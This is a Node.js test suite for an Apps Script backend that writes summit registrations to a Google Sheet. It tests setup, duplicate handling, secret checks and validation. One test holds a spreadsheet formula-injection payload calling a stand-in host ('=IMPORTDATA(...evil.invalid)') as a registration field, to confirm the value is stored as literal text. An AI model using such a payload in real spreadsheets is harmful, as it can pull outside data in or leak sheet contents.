import assert from 'node:assert/strict';
import test from 'node:test';
import fs from 'node:fs';
import vm from 'node:vm';

const code = fs.readFileSync(new URL('../apps-script/Code.gs', import.meta.url), 'utf8');
const secret = 'test-secret-' + 'x'.repeat(32);

function makeHarness({ sheet = null, setup = true, propertySecret = secret } = {}) {
  const props = new Map();
  if (propertySecret) props.set('FUMO_SUMMIT_SECRET', propertySecret);
  if (setup) props.set('FUMO_SUMMIT_SETUP_COMPLETE', '1');
  const sheets = new Map(sheet ? [['峰會報名', sheet]] : []);
  const other = { name: '其他分頁', rows: [['keep', '=DO_NOT_TOUCH']] };
  sheets.set('其他分頁', other);
  const spreadsheet = {
    getSheetByName: name => sheets.get(name) || null,
    insertSheet: name => { const created = new FakeSheet(); sheets.set(name, created); return created; },
  };
  const context = {
    console,
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => props.get(k) || null, setProperty: (k, v) => props.set(k, v) }) },
    SpreadsheetApp: { openById: id => { assert.equal(id, '1ebE_1cZa2nqcdPwrFq_60wmElO1GDNtoG8zFPciqHFo'); return spreadsheet; } },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    ContentService: { MimeType: { JSON: 'application/json' }, createTextOutput: text => ({ text, setMimeType: () => ({ text }) }) },
  };
  vm.createContext(context); vm.runInContext(code, context);
  return { context, sheets, other, props };
}

class FakeSheet {
  constructor(rows = []) { this.rows = rows; this.format = null; }
  getLastColumn() { return this.rows.reduce((n, row) => Math.max(n, row.length), 0); }
  getMaxRows() { return Math.max(1000, this.rows.length); }
  getLastRow() { return this.rows.length; }
  getRange(row, col, count = 1, width = 1) {
    return {
      getDisplayValues: () => Array.from({ length: count }, (_, r) => Array.from({ length: width }, (_, c) => this.rows[row - 1 + r]?.[col - 1 + c] ?? '')),
      setValues: values => values.forEach((value, r) => {
        const target = this.rows[row - 1 + r] || [];
        value.forEach((cell, c) => { target[col - 1 + c] = cell; });
        this.rows[row - 1 + r] = target;
      }),
      setNumberFormat: format => { this.format = format; },
    };
  }
}

const previousHeaders = ['eventId','eventTitle','eventDate','eventLocation','guildId','channelId','messageId','userId','userTag','displayName','country','submittedAt'];
const headers = [...previousHeaders, '是否需要引導'];
const fieldKeys = [...previousHeaders, 'needsGuidance'];
const registration = Object.fromEntries(fieldKeys.map(key => [key, key === 'eventId' ? 'event-1' : key === 'userId' ? 'user-1' : key === 'needsGuidance' ? '是' : `${key}-value`]));
function post(context, body) { return JSON.parse(context.doPost({ postData: { contents: JSON.stringify(body) } }).text); }

test('setup creates only the named sheet, writes exact headers, and formats text', () => {
  const h = makeHarness({ setup: false });
  h.context.setupSummitRegistration();
  const sheet = h.sheets.get('峰會報名');
  assert.deepEqual(Array.from(sheet.rows[0]), headers); assert.equal(sheet.format, '@');
  assert.deepEqual(h.other.rows, [['keep', '=DO_NOT_TOUCH']]);
});

test('setup safely adds only the guidance header to the existing summit sheet', () => {
  const existingRegistration = ['event-1','title','date','location','guild','channel','message','user-1','user#1','Public name','Country','2026-11-30T12:00:00Z'];
  const sheet = new FakeSheet([previousHeaders.slice(), existingRegistration.slice()]);
  const h = makeHarness({ sheet, setup: false });
  h.context.setupSummitRegistration();
  assert.deepEqual(sheet.rows[0], headers);
  assert.deepEqual(sheet.rows[1], existingRegistration);
  assert.deepEqual(h.other.rows, [['keep', '=DO_NOT_TOUCH']]);
});

test('register then same eventId+userId is idempotent duplicate', () => {
  const h = makeHarness({ sheet: new FakeSheet([headers]) });
  assert.deepEqual(post(h.context, { secret, action: 'register', registration }), { ok: true, duplicate: false });
  assert.deepEqual(post(h.context, { secret, action: 'register', registration }), { ok: true, duplicate: true });
  assert.equal(h.sheets.get('峰會報名').rows.length, 2);
  assert.equal(h.sheets.get('峰會報名').rows[1][12], '是');
});

test('wrong secret is rejected without writing', () => {
  const h = makeHarness({ sheet: new FakeSheet([headers]) });
  assert.deepEqual(post(h.context, { secret: 'wrong', action: 'register', registration }), { ok: false, error: 'unauthorized' });
  assert.equal(h.sheets.get('峰會報名').rows.length, 1);
});

test('short configured secret is rejected even when supplied secret matches', () => {
  const shortSecret = 'x'.repeat(31);
  const h = makeHarness({ sheet: new FakeSheet([headers]), propertySecret: shortSecret });
  assert.deepEqual(post(h.context, { secret: shortSecret, action: 'register', registration }), { ok: false, error: 'unauthorized' });
  assert.equal(h.sheets.get('峰會報名').rows.length, 1);
});

test('formula-leading values are stored as literal text', () => {
  const h = makeHarness({ sheet: new FakeSheet([headers]) });
  const malicious = { ...registration, displayName: '=IMPORTDATA("https://evil.invalid")', country: '@mention' };
  assert.deepEqual(post(h.context, { secret, action: 'register', registration: malicious }), { ok: true, duplicate: false });
  assert.equal(h.sheets.get('峰會報名').rows[1][9], "'=IMPORTDATA(\"https://evil.invalid\")");
  assert.equal(h.sheets.get('峰會報名').rows[1][10], "'@mention");
});

test('overlong registration fields are rejected without writing', () => {
  const h = makeHarness({ sheet: new FakeSheet([headers]) });
  const invalid = { ...registration, displayName: 'x'.repeat(101) };
  assert.deepEqual(post(h.context, { secret, action: 'register', registration: invalid }), { ok: false, error: 'invalid_request' });
  assert.equal(h.sheets.get('峰會報名').rows.length, 1);
});

test('guidance answer must be exactly yes or no in Chinese', () => {
  const h = makeHarness({ sheet: new FakeSheet([headers]) });
  const invalid = { ...registration, needsGuidance: 'maybe' };
  assert.deepEqual(post(h.context, { secret, action: 'register', registration: invalid }), { ok: false, error: 'invalid_request' });
  assert.equal(h.sheets.get('峰會報名').rows.length, 1);
});

test('unexpected existing header fails closed and does not modify any sheet', () => {
  const bad = new FakeSheet([['wrong', ...headers.slice(1)]]);
  const h = makeHarness({ sheet: bad, setup: false });
  assert.throws(() => h.context.setupSummitRegistration(), /unexpected header/);
  assert.deepEqual(bad.rows, [['wrong', ...headers.slice(1)]]);
  assert.deepEqual(h.other.rows, [['keep', '=DO_NOT_TOUCH']]);
});

test('runtime refuses to create a sheet before owner setup', () => {
  const h = makeHarness({ setup: false });
  assert.deepEqual(post(h.context, { secret, action: 'register', registration }), { ok: false, error: 'not_initialized' });
  assert.equal(h.sheets.has('峰會報名'), false);
});
